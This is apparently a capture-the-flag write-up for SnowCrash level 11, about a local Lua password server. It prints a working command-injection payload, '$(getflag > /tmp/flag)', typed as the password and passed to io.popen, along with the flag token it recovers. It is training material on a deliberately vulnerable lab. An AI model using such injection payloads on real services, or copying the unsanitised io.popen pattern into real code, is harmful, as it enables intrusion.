First thing we have a lua script wich runs a server on localhost:5151 wich requieres a password, but after looking at the script even having the good password won't help.
```
  local h = hash(l)
    if h ~= "f05d1d066fb246efe0c6f7d095f909a7a0cf34a0" then
      client:send("Erf nope..\n");
    else
      client:send("Gz you dumb*\n")
    end
```
__
In the lua script we also have a hash function that handels user input and executes it using `io.popen`
```
level11@SnowCrash:~$ nc localhost 5151
Password: $(getflag > /tmp/flag)
Erf nope..
level11@SnowCrash:~$ cat /tmp/flag
Check flag.Here is your token : fa6v5ateaw21peobuub8ipe6s
```
